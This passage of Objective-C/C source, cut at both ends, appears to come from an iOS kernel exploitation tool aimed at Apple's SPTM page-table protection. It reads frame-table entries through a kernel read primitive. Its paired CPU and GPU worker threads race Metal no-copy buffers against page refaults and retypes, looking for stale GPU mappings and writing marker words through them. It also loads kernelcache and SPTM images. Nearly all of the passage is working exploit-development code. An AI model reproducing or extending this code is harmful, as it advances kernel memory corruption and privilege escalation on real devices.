    }

    // ---- A2d. GPU range-pin / transient frame_acquire policy probe ----
    fl_stage_trace_write("stage=lockword-gpurange-start");
    if (gMTLDevice && gFLGMMU) {
        enum { GR_N = 128 };
        const size_t grSpan = (size_t)GR_N * pg;
        const size_t grReserve = grSpan + align;
        uint8_t *grres = mmap(NULL, grReserve, PROT_NONE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (grres != MAP_FAILED) {
            uintptr_t gral = ((uintptr_t)grres + (align - 1)) &
                             ~(uintptr_t)(align - 1);
            uint8_t *grbase = (uint8_t *)gral;
            NSString *grpath = [NSTemporaryDirectory()
                stringByAppendingPathComponent:@"sptm-lw-gprange"];
            int grfd = open(grpath.fileSystemRepresentation,
                            O_RDWR | O_CREAT | O_TRUNC, 0600);
            if (grfd >= 0) {
                uint8_t *gb = calloc(1, pg);
                if (gb) {
                    for (size_t i = 0; i < pg; i += 4096)
                        gb[i] = (uint8_t)(0x70 + (i >> 12));
                    (void)pwrite(grfd, gb, pg, 0);
                    free(gb);
                }
                int grmapped = 0;
                for (int i = 0; i < GR_N; i++) {
                    void *r = mmap(grbase + (size_t)i * pg, pg,
                                   PROT_READ | PROT_WRITE,
                                   MAP_SHARED | MAP_FIXED, grfd, 0);
                    if (r == MAP_FAILED) break;
                    grbase[(size_t)i * pg] = (uint8_t)i;
                    grmapped++;
                }
                fl_log("v1.11 lockword gpurange: mapped=%d/%d base=%p span=%zu",
                       grmapped, GR_N, grbase, grSpan);
                if (grmapped == GR_N) {
                    uint64_t gpa = 0, gleaf = 0;
                    if (fl_krw_probe_page_pa((uint64_t)grbase,
                                             &gpa, &gleaf)) {
                        memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                        atomic_store(&gFL_Lw.dataPa, gpa);
                        atomic_store(&gFL_Lw.leafPa, 0);
                        pthread_t gsthr;
                        bool gs = pthread_create(&gsthr, NULL,
                                                 fl_lw_sampler,
                                                 &gFL_Lw) == 0;
                        usleep(10000);
                        fl_stage_trace_write("stage=gpurange-big-create");
                        @try {
                            @autoreleasepool {
                                id<MTLBuffer> big =
                                    [gMTLDevice newBufferWithBytesNoCopy:grbase
                                        length:grSpan
                                        options:MTLResourceStorageModeShared
                                        deallocator:^(void *q, NSUInteger l) {
                                    (void)q; (void)l;
                                }];
                                uint64_t lo = 0, hi = 0;
                                (void)fl_krw_fte_raw(gpa, &lo, &hi);
                                fl_log("v1.11 lockword gpurange: bigBuffer=%s "
                                       "lock=0x%04x hi=0x%016llx",
                                       big ? "ok" : "nil", (unsigned)(lo & 0xffff),
                                       (unsigned long long)hi);
                                if (big) {
                                    fl_stage_trace_write("stage=gpurange-big-prime");
                                    NSError *err = nil;
                                    BOOL ok = [gFLGMMU legacyCopyFrom:big
                                                                 words:pg / 4
                                                                 error:&err];
                                    (void)fl_krw_fte_raw(gpa, &lo, &hi);
                                    fl_log("v1.11 lockword gpurange: prime=%s "
                                           "lock=0x%04x hi=0x%016llx err=%s",
                                           ok ? "OK" : "FAIL",
                                           (unsigned)(lo & 0xffff),
                                           (unsigned long long)hi,
                                           err ? err.localizedDescription.UTF8String : "none");
                                    usleep(20000);
                                    big = nil;
                                }
                            }
                        } @catch (NSException *ex) {
                            fl_log("v1.11 lockword gpurange: big exception=%s: %s",
                                   ex.name.UTF8String ?: "?",
                                   ex.reason.UTF8String ?: "?");
                        }
                        usleep(20000);
                        atomic_store(&gFL_Lw.stop, 1);
                        if (gs) pthread_join(gsthr, NULL);
                        uint32_t lmax = atomic_load(&gFL_Lw.dataMax);
                        unsigned long lhigh = atomic_load(&gFL_Lw.dataHigh);
                        fl_log("v1.11 lockword gpurange: transient max=0x%04x high=%lu",
                               lmax, lhigh);
                    }
                }
                close(grfd);
                unlink(grpath.fileSystemRepresentation);
            }
            munmap(grres, grReserve);
        }

        // Debug-page transient policy probe.
        if (gFL_DebugReady && gFL_DebugMap) {
            volatile uint8_t dv = gFL_DebugMap[0];
            (void)dv;
            fl_barrier();
            uint64_t dpa = 0, dleaf = 0;
            if (fl_krw_probe_page_pa((uint64_t)gFL_DebugMap, &dpa, &dleaf)) {
                uint64_t lo = 0, hi = 0;
                (void)fl_krw_fte_raw(dpa, &lo, &hi);
                uint8_t dt = (uint8_t)((lo >> 16) & 0xff);
                memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                atomic_store(&gFL_Lw.dataPa, dpa);
                pthread_t dsthr;
                bool ds = pthread_create(&dsthr, NULL, fl_lw_sampler,
                                         &gFL_Lw) == 0;
                usleep(10000);
                fl_stage_trace_write("stage=gpurange-debug-create");
                @try {
                    @autoreleasepool {
                        id<MTLBuffer> db =
                            [gMTLDevice newBufferWithBytesNoCopy:gFL_DebugMap
                                length:pg
                                options:MTLResourceStorageModeShared
                                deallocator:^(void *q, NSUInteger l) {
                            (void)q; (void)l;
                        }];
                        fl_log("v1.11 lockword gpurange: debug type=0x%02x(%s) "
                               "newBuffer=%s",
                               dt, fl_fte_type_name(dt), db ? "ok" : "nil");
                        if (db) {
                            fl_stage_trace_write("stage=gpurange-debug-prime");
                            NSError *err = nil;
                            BOOL ok = [gFLGMMU legacyCopyFrom:db
                                                         words:pg / 4 error:&err];
                            fl_log("v1.11 lockword gpurange: debug prime=%s err=%s",
                                   ok ? "OK" : "FAIL",
                                   err ? err.localizedDescription.UTF8String : "none");
                            usleep(10000);
                            db = nil;
                        }
                    }
                } @catch (NSException *ex) {
                    fl_log("v1.11 lockword gpurange: debug exception=%s: %s",
                           ex.name.UTF8String ?: "?",
                           ex.reason.UTF8String ?: "?");
                }
                usleep(10000);
                atomic_store(&gFL_Lw.stop, 1);
                if (ds) pthread_join(dsthr, NULL);
                fl_log("v1.11 lockword gpurange: debug transient max=0x%04x high=%lu",
                       atomic_load(&gFL_Lw.dataMax),
                       atomic_load(&gFL_Lw.dataHigh));
            }
        }
    } else {
        fl_log("v1.11 lockword gpurange: skipped mtl=%d gmmu=%d",
               gMTLDevice ? 1 : 0, gFLGMMU ? 1 : 0);
    }

    // ---- A3. Shared-region page-table frame sampling ----
    fl_stage_trace_write("stage=v1.11-shared-start");
    {
        void *msym = dlsym(RTLD_DEFAULT, "memset");
        if (!msym) msym = dlsym(RTLD_DEFAULT, "malloc");
        if (msym) {
            uint64_t scva = (uint64_t)(uintptr_t)msym;
            uint64_t midPa = 0, leafPa = 0;
            bool wok = fl_krw_find_leaf_table(scva, &midPa, &leafPa);
            fl_log("v1.11 lockword shared: va=0x%llx walk=%d midPa=0x%llx "
                   "leafPa=0x%llx rootPa=0x%llx",
                   (unsigned long long)scva, wok ? 1 : 0,
                   (unsigned long long)midPa, (unsigned long long)leafPa,
                   (unsigned long long)gFLKRW.root_pa);
            if (wok) {
                uint64_t lo = 0, hi = 0;
                if (fl_krw_fte_raw(midPa, &lo, &hi))
                    fl_log("v1.11 lockword shared: mid FTE lo=0x%016llx "
                           "hi=0x%016llx type=0x%02x(%s) flags=0x%02x "
                           "lock=0x%04x",
                           (unsigned long long)lo,
                           (unsigned long long)hi,
                           (unsigned)((lo >> 16) & 0xff),
                           fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                           (unsigned)((lo >> 24) & 0xff),
                           (unsigned)(lo & 0xffff));
                lo = 0; hi = 0;
                if (fl_krw_fte_raw(leafPa, &lo, &hi))
                    fl_log("v1.11 lockword shared: leaf FTE lo=0x%016llx "
                           "hi=0x%016llx type=0x%02x(%s) flags=0x%02x "
                           "lock=0x%04x",
                           (unsigned long long)lo,
                           (unsigned long long)hi,
                           (unsigned)((lo >> 16) & 0xff),
                           fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                           (unsigned)((lo >> 24) & 0xff),
                           (unsigned)(lo & 0xffff));
                memset(&gFL_Lw, 0, sizeof(gFL_Lw));
                atomic_store(&gFL_Lw.dataPa, midPa);
                atomic_store(&gFL_Lw.leafPa, leafPa);
                pthread_t sthr;
                bool started = pthread_create(&sthr, NULL, fl_lw_sampler,
                                              &gFL_Lw) == 0;
                // Idle sampling while system/shared-region activity runs.
                usleep(300000);

                // Read-only idle sampling only. Do NOT mprotect/dlopen shared-cache
                // pages while the Terminus socket carrier is live.
                usleep(300000);
                unsigned long smp = atomic_load(&gFL_Lw.samples);
                uint32_t mmax = atomic_load(&gFL_Lw.dataMax);
                uint32_t lmax = atomic_load(&gFL_Lw.leafMax);
                unsigned long mhi = atomic_load(&gFL_Lw.dataHigh);
                unsigned long lhi = atomic_load(&gFL_Lw.leafHigh);
                atomic_store(&gFL_Lw.stop, 1);
                if (started) pthread_join(sthr, NULL);
                fl_log("v1.11 lockword shared: samples=%lu midMax=0x%04x "
                       "midHigh=%lu leafMax=0x%04x leafHigh=%lu "
                       "(read-only idle)",
                       smp, mmax, mhi, lmax, lhi);
                fl_stage_trace_write("stage=lockword-shared-done");
            }
        } else {
            fl_log("v1.11 lockword shared: no shared symbol found");
        }
    }

    // ---- B. Read-only FTE check (planting disabled: FTE aperture is RO) ----
    fl_stage_trace_write("stage=lockword-readonly-check");
    if (gFL_DebugReady && gFL_DebugMap) {
        volatile uint8_t dbgv = gFL_DebugMap[0];
        (void)dbgv;
        fl_barrier();
        uint64_t dpa = 0, dleaf = 0;
        if (fl_krw_probe_page_pa((uint64_t)gFL_DebugMap, &dpa, &dleaf)) {
            uint64_t lo = 0, hi = 0;
            if (fl_krw_fte_raw(dpa, &lo, &hi))
                fl_log("v1.11 lockword debug: pa=0x%llx type=0x%02x(%s) "
                       "flags=0x%02x lock=0x%04x hi=0x%016llx "
                       "(read-only; plant disabled)",
                       (unsigned long long)dpa,
                       (unsigned)((lo >> 16) & 0xff),
                       fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                       (unsigned)((lo >> 24) & 0xff),
                       (unsigned)(lo & 0xffff),
                       (unsigned long long)hi);
            else
                fl_log("v1.11 lockword debug: FTE read failed");
        } else {
            fl_log("v1.11 lockword debug: pmap walk failed after refault");
        }
    } else {
        fl_log("v1.11 lockword debug: skipped ready=%d map=%d",
               gFL_DebugReady ? 1 : 0, gFL_DebugMap ? 1 : 0);
    }
    {
        uint8_t *plain = mmap(NULL, pg, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANON, -1, 0);
        if (plain != MAP_FAILED) {
            plain[0] = 0x33;
            fl_barrier();
            uint64_t ppa = 0, plea = 0;
            if (fl_krw_probe_page_pa((uint64_t)plain, &ppa, &plea)) {
                uint64_t lo = 0, hi = 0;
                if (fl_krw_fte_raw(ppa, &lo, &hi))
                    fl_log("v1.11 lockword plain: pa=0x%llx type=0x%02x(%s) "
                           "lock=0x%04x hi=0x%016llx",
                           (unsigned long long)ppa,
                           (unsigned)((lo >> 16) & 0xff),
                           fl_fte_type_name((uint8_t)((lo >> 16) & 0xff)),
                           (unsigned)(lo & 0xffff),
                           (unsigned long long)hi);
            }
            munmap(plain, pg);
        }
    }
    fl_stage_trace_write("stage=v1.11-probe-done");
    usleep(100000);
#else
    fl_log("v1.11 lockword probe: unavailable (no Terminus)");
#endif
}

static void *dbg_v53_retype_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugMap || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t size = gFL_DebugSize;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf, size, 0);
        if (wr == (ssize_t)size)
            atomic_fetch_add_explicit(&gFL_V53PwriteOk, 1,
                                      memory_order_relaxed);
        sigjmp_buf jb;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            for (size_t off = 0; off < size; off += pg) {
                volatile uint8_t v = gFL_DebugMap[off];
                (void)v;
            }
            fl_set_debug_jmp(NULL);
            atomic_fetch_add_explicit(&gFL_V53RefaultOk, 1,
                                      memory_order_relaxed);
        } else {
            atomic_fetch_add_explicit(&gFL_V53Sigbus, 1,
                                      memory_order_relaxed);
        }
    }
    return NULL;
}

static void *dbg_v53_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugMap || !gFL_DebugBuf ||
        !gPageSize || !gFL_DebugSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    unsigned long i = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        @autoreleasepool {
            size_t pgidx = (size_t)(i % npages);
            size_t off = pgidx * pg;
            uint8_t *p = gFL_DebugMap + off;
            uint8_t saved[256];
            memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
            uint32_t origWord = 0;
            memcpy(&origWord, saved, sizeof(origWord));
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            if (b) {
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b words:pg / 4 error:&err];
                if (primeOk)
                    atomic_fetch_add_explicit(&gFL_V53PrimeOk, 1,
                                              memory_order_relaxed);
                else {
                    atomic_fetch_add_explicit(&gFL_V53PrimeFail, 1,
                                              memory_order_relaxed);
                    if (atomic_exchange_explicit(&gFL_V53ErrLogged, 1,
                                                 memory_order_relaxed) == 0)
                        fl_log("v1.11 v53race prime failed: %s",
                               err ? err.localizedDescription.UTF8String : "?");
                }
                NSError *werr = nil;
                BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                   fromBytes:marker
                                                   wordCount:64
                                                       error:&werr];
                (void)wok;
                NSError *verr = nil;
                BOOL vok = [gFLGMMU legacyCopyFrom:b words:64 error:&verr];
                uint32_t after = 0;
                if (vok && gFLGMMU.scratch)
                    memcpy(&after, gFLGMMU.scratch.contents, sizeof(after));
                if (after == 0x57524954u)
                    atomic_fetch_add_explicit(&gFL_V53Changed, 1,
                                              memory_order_relaxed);
                NSError *rerr = nil;
                BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                   fromBytes:saved
                                                   wordCount:64
                                                       error:&rerr];
                NSError *v2err = nil;
                BOOL v2ok = [gFLGMMU legacyCopyFrom:b words:64 error:&v2err];
                uint32_t restored = 0;
                if (v2ok && gFLGMMU.scratch)
                    memcpy(&restored, gFLGMMU.scratch.contents, sizeof(restored));
                if (rok && restored == origWord)
                    atomic_fetch_add_explicit(&gFL_V53Restored, 1,
                                              memory_order_relaxed);
                b = nil;
            }
            atomic_fetch_add_explicit(&gFL_V53GpuIters, 1,
                                      memory_order_relaxed);
        }
        i++;
    }
    return NULL;
}

static void *dbg_sweep_cpu_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugRWMap || !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long attempts = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        attempts++;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        (void)pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        (void)fsync(gFL_DebugFd);
        long long d_ns = (long long)((attempts - 1u) % 2001u) * 10LL;
        atomic_store_explicit(&gFL_SweepPage, pgidx, memory_order_release);
        atomic_store_explicit(&gFL_SweepDelayNs, d_ns, memory_order_release);
        while (atomic_load_explicit(&gFL_SweepGpuWait,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_store_explicit(&gFL_SweepGo, (int)attempts,
                              memory_order_release);
        if (d_ns > 0) fl_busy_wait_ns(d_ns);
        sigjmp_buf jb;
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            volatile uint8_t v = gFL_DebugRWMap[off];
            (void)v;
            fl_set_debug_jmp(NULL);
            atomic_fetch_add_explicit(&gFL_SweepRefaultOk, 1,
                                      memory_order_relaxed);
            atomic_store_explicit(&gFL_SweepRefaultOkId, (int)attempts,
                                  memory_order_release);
            int bi = (int)(d_ns / 1000LL);
            if (bi < 0) bi = 0;
            if (bi >= FL_SWEEP_BUCKETS) bi = FL_SWEEP_BUCKETS - 1;
            atomic_fetch_add_explicit(&gFL_SweepBRefault[bi], 1,
                                      memory_order_relaxed);
        } else {
            unsigned long sb = atomic_fetch_add_explicit(
                &gFL_SweepSigbus, 1, memory_order_relaxed) + 1;
            atomic_store_explicit(&gFL_SweepRefaultOkId, -(int)attempts,
                                  memory_order_release);
            int bi = (int)(d_ns / 1000LL);
            if (bi < 0) bi = 0;
            if (bi >= FL_SWEEP_BUCKETS) bi = FL_SWEEP_BUCKETS - 1;
            atomic_fetch_add_explicit(&gFL_SweepBSigbus[bi], 1,
                                      memory_order_relaxed);
            if (sb == 1)
                fl_log("v1.11 sweep: refault SIGBUS code=%d",
                       atomic_load(&gFL_LastSigcode));
        }
        atomic_store_explicit(&gFL_SweepRefaultDone, (int)attempts,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_SweepGpuDone,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_fetch_add_explicit(&gFL_SweepIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *dbg_sweep_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugPlainMap || !gFL_DebugSize ||
        !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    int next = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        next++;
        atomic_store_explicit(&gFL_SweepGpuWait, next,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_SweepGo,
                                    memory_order_acquire) < next &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        int pgidx = atomic_load_explicit(&gFL_SweepPage,
                                         memory_order_acquire);
        long long d_ns = atomic_load_explicit(&gFL_SweepDelayNs,
                                              memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        @autoreleasepool {
            uint8_t *p = gFL_DebugPlainMap + off;
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            if (!b) {
                atomic_fetch_add_explicit(&gFL_SweepPrimeFail, 1,
                                          memory_order_relaxed);
            } else {
                bool refaultedBefore = atomic_load_explicit(
                    &gFL_SweepRefaultOkId, memory_order_acquire) == next;
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b
                                                  words:pg / 4
                                                  error:&err];
                int bi = (int)(d_ns / 1000LL);
                if (bi < 0) bi = 0;
                if (bi >= FL_SWEEP_BUCKETS) bi = FL_SWEEP_BUCKETS - 1;
                if (primeOk) {
                    atomic_fetch_add_explicit(&gFL_SweepPrimeOk, 1,
                                              memory_order_relaxed);
                    atomic_fetch_add_explicit(&gFL_SweepBPrimeOk[bi], 1,
                                              memory_order_relaxed);
                    if (refaultedBefore) {
                        unsigned long n = atomic_fetch_add_explicit(
                            &gFL_SweepStaleCand, 1, memory_order_relaxed) + 1;
                        atomic_fetch_add_explicit(&gFL_SweepBStale[bi], 1,
                                                  memory_order_relaxed);
                        if (n <= 16)
                            fl_log("v1.11 sweep STALE-CANDIDATE n=%lu attempt=%d "
                                   "delay_ns=%lld refault_before=1", n, next,
                                   d_ns);
                    } else if (atomic_fetch_add_explicit(
                                   &gFL_SweepLogCount, 1,
                                   memory_order_relaxed) < 8) {
                        fl_log("v1.11 sweep early-pin attempt=%d delay_ns=%lld",
                               next, d_ns);
                    }
                } else {
                    atomic_fetch_add_explicit(&gFL_SweepPrimeFail, 1,
                                              memory_order_relaxed);
                    atomic_fetch_add_explicit(&gFL_SweepBPrimeFail[bi], 1,
                                              memory_order_relaxed);
                }
                /* Keep the buffer alive until CPU refault completes. */
                while (atomic_load_explicit(&gFL_SweepRefaultDone,
                                            memory_order_acquire) < next &&
                       !atomic_load_explicit(&gFL_Stop,
                                             memory_order_relaxed)) {
                    fl_cpu_relax();
                }
                b = nil;
            }
        }
        atomic_store_explicit(&gFL_SweepGpuDone, next,
                              memory_order_release);
    }
    return NULL;
}

static void *dbg_post_retype_cpu_worker(void *arg)
{
    (void)arg;
    if (!gFL_DebugReady || !gFL_DebugFd || !gFL_DebugBuf ||
        !gFL_DebugRWMap || !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    unsigned long attempts = 0;
    int loggedFirst = 0;
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        attempts++;
        int pgidx = (int)((attempts - 1u) % npages);
        size_t off = (size_t)pgidx * pg;
        if (!loggedFirst)
            fl_log("v1.11 post-retype cpu: first attempt pwrite fd=%d off=0x%zx",
                   gFL_DebugFd, off);
        errno = 0;
        ssize_t wr = pwrite(gFL_DebugFd, gFL_DebugBuf + off, pg, (off_t)off);
        int pwerr = errno;
        if (!loggedFirst)
            fl_log("v1.11 post-retype cpu: pwrite=%zd errno=%d", wr, pwerr);
        errno = 0;
        int fsr = fsync(gFL_DebugFd);
        int fserr = errno;
        if (!loggedFirst)
            fl_log("v1.11 post-retype cpu: fsync=%d errno=%d", fsr, fserr);
        sigjmp_buf jb;
        bool refaulted = false;
        if (!loggedFirst)
            fl_log("v1.11 post-retype cpu: about to fault rwmap=%p off=0x%zx",
                   gFL_DebugRWMap, off);
        if (sigsetjmp(jb, 1) == 0) {
            fl_set_debug_jmp(&jb);
            __asm__ volatile("" ::: "memory");
            volatile uint8_t v = gFL_DebugRWMap[off];
            (void)v;
            fl_set_debug_jmp(NULL);
            refaulted = true;
            if (!loggedFirst) {
                fl_log("v1.11 post-retype cpu: first refault OK");
                loggedFirst = 1;
            }
            atomic_fetch_add_explicit(&gFL_PostRetypeRefaultOk, 1,
                                      memory_order_relaxed);
        } else {
            unsigned long sb = atomic_fetch_add_explicit(
                &gFL_PostRetypeSigbus, 1, memory_order_relaxed) + 1;
            if (!loggedFirst) {
                fl_log("v1.11 post-retype cpu: first refault SIGBUS code=%d",
                       atomic_load(&gFL_LastSigcode));
                loggedFirst = 1;
            }
            usleep(100);
            continue;
        }
        if (!refaulted) continue;
        atomic_store_explicit(&gFL_PostRetypePage, pgidx,
                              memory_order_release);
        atomic_store_explicit(&gFL_PostRetypeGo, (int)attempts,
                              memory_order_release);
        while (atomic_load_explicit(&gFL_PostRetypeGpuDone,
                                    memory_order_acquire) < (int)attempts &&
               !atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
            fl_cpu_relax();
        }
        atomic_fetch_add_explicit(&gFL_PostRetypeIters, 1,
                                  memory_order_relaxed);
    }
    return NULL;
}

static void *dbg_post_retype_gpu_worker(void *arg)
{
    (void)arg;
    id<MTLDevice> device = gMTLDevice;
    if (!device || !gFLGMMU || !gFL_DebugPlainMap || !gFL_DebugBuf ||
        !gFL_DebugSize || !gPageSize) {
        while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed))
            fl_sleep_ms(1);
        return NULL;
    }
    const size_t pg = gPageSize;
    const size_t npages = gFL_DebugSize / pg;
    uint32_t marker[64];
    for (int i = 0; i < 64; i++) marker[i] = 0x57524954u;
    int seen = 0;
    int gmode = atomic_load_explicit(&gFL_GPUUseDebugRW,
                                     memory_order_acquire);
    uint8_t *gpubase = (gmode == 2) ? gFL_DebugMap :
        ((gmode == 1) ? gFL_DebugRWMap : gFL_DebugPlainMap);
    while (!atomic_load_explicit(&gFL_Stop, memory_order_relaxed)) {
        int go = atomic_load_explicit(&gFL_PostRetypeGo,
                                      memory_order_acquire);
        if (go == seen || go == 0) {
            fl_cpu_relax();
            continue;
        }
        seen = go;
        int pgidx = atomic_load_explicit(&gFL_PostRetypePage,
                                         memory_order_acquire);
        if (pgidx < 0 || (size_t)pgidx >= npages) pgidx = 0;
        size_t off = (size_t)pgidx * pg;
        @autoreleasepool {
            uint8_t *p = gpubase + off;
            uint8_t saved[256];
            memcpy(saved, gFL_DebugBuf + off, sizeof(saved));
            uint32_t origWord = 0;
            memcpy(&origWord, saved, sizeof(origWord));
            id<MTLBuffer> b =
                [device newBufferWithBytesNoCopy:p
                                          length:pg
                                         options:MTLResourceStorageModeShared
                                     deallocator:^(void *q, NSUInteger l) {
                (void)q; (void)l;
            }];
            if (!b) {
                unsigned long n = atomic_fetch_add_explicit(
                    &gFL_PostRetypePrimeFail, 1, memory_order_relaxed) + 1;
                if (n == 1)
                    fl_log("v1.11 post-retype: newBufferWithBytesNoCopy nil");
            } else {
                NSError *err = nil;
                BOOL primeOk = [gFLGMMU legacyCopyFrom:b
                                                  words:pg / 4
                                                  error:&err];
                if (!primeOk) {
                    unsigned long n = atomic_fetch_add_explicit(
                        &gFL_PostRetypePrimeFail, 1,
                        memory_order_relaxed) + 1;
                    if (n == 1)
                        fl_log("v1.11 post-retype: prime failed: %s",
                               err ? err.localizedDescription.UTF8String : "?");
                } else {
                    atomic_fetch_add_explicit(&gFL_PostRetypePrimeOk, 1,
                                              memory_order_relaxed);
                    NSError *werr = nil;
                    BOOL wok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                       fromBytes:marker
                                                       wordCount:64
                                                           error:&werr];
                    if (wok)
                        atomic_fetch_add_explicit(&gFL_PostRetypeWritesOk, 1,
                                                  memory_order_relaxed);
                    NSError *verr = nil;
                    BOOL vok = [gFLGMMU legacyCopyFrom:b
                                                  words:64
                                                  error:&verr];
                    uint32_t after = 0;
                    if (vok && gFLGMMU.scratch)
                        memcpy(&after, gFLGMMU.scratch.contents,
                               sizeof(after));
                    if (after == 0x57524954u)
                        atomic_fetch_add_explicit(&gFL_PostRetypeChanged, 1,
                                                  memory_order_relaxed);
                    NSError *rerr = nil;
                    BOOL rok = [gFLGMMU legacyCopyWordsToBuffer:b
                                                       fromBytes:saved
                                                       wordCount:64
                                                           error:&rerr];
                    NSError *v2err = nil;
                    BOOL v2ok = [gFLGMMU legacyCopyFrom:b
                                                  words:64
                                                  error:&v2err];
                    uint32_t restored = 0;
                    if (v2ok && gFLGMMU.scratch)
                        memcpy(&restored, gFLGMMU.scratch.contents,
                               sizeof(restored));
                    if (rok && restored == origWord)
                        atomic_fetch_add_explicit(&gFL_PostRetypeRestored, 1,
                                                  memory_order_relaxed);
                }
                b = nil;
            }
        }
        atomic_store_explicit(&gFL_PostRetypeGpuDone, seen,
                              memory_order_release);
    }
    return NULL;
}

static bool fl_krw_write_all(int fd, const void *buf, size_t n)
{
    const uint8_t *p = (const uint8_t *)buf;
    size_t done = 0;
    while (done < n) {
        ssize_t w = write(fd, p + done, n - done);
        if (w <= 0) return false;
        done += (size_t)w;
    }
    return true;
}

#if SPTM_FRAMELOCK_HAVE_XPF
static bool fl_krw_init_fte(void)
{
    if (gFLKRW.fte_ready) return true;
    char machine[64] = {0}, build[64] = {0};
    size_t len = sizeof(machine);
    if (sysctlbyname("hw.machine", machine, &len, NULL, 0) != 0)
        machine[0] = 0;
    len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0)
        build[0] = 0;
    NSString *caches = NSSearchPathForDirectoriesInDomains(
        NSCachesDirectory, NSUserDomainMask, YES).firstObject;
    if (!caches.length) return false;
    NSString *kcdir = [caches stringByAppendingPathComponent:@"Kernelcaches"];
    NSString *kc = [kcdir stringByAppendingPathComponent:
        [NSString stringWithFormat:@"kernelcache.%s-%s.im4p",
         machine, build]];
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:kc]) {
        NSArray<NSString *> *files =
            [fm contentsOfDirectoryAtPath:kcdir error:nil];
        for (NSString *f in files) {
            if ([f hasPrefix:@"kernelcache"] && [f hasSuffix:@".im4p"]) {
                kc = [kcdir stringByAppendingPathComponent:f];
                break;
            }
        }
    }
    if (![fm fileExistsAtPath:kc]) {
        NSString *bundled = [[NSBundle mainBundle]
            pathForResource:@"kernelcache.iPad19,1-24B8156" ofType:nil];
        if (!bundled.length) bundled = [[NSBundle mainBundle]
            pathForResource:@"kernelcache" ofType:nil];
        if (bundled.length) {
            kc = bundled;
            fl_log("krw FTE: using bundled kernelcache %s",
                   kc.UTF8String);
        } else {
            fl_log("krw FTE: kernelcache not found at %s", kc.UTF8String);
            return false;
        }
    }
    NSString *sptm = [[NSBundle mainBundle]
        pathForResource:@"sptm.t8160.im4p" ofType:nil];
    if (!sptm.length) sptm = [[NSBundle mainBundle]
        pathForResource:@"sptm.t8160" ofType:@"im4p"];
    if (!sptm.length) {
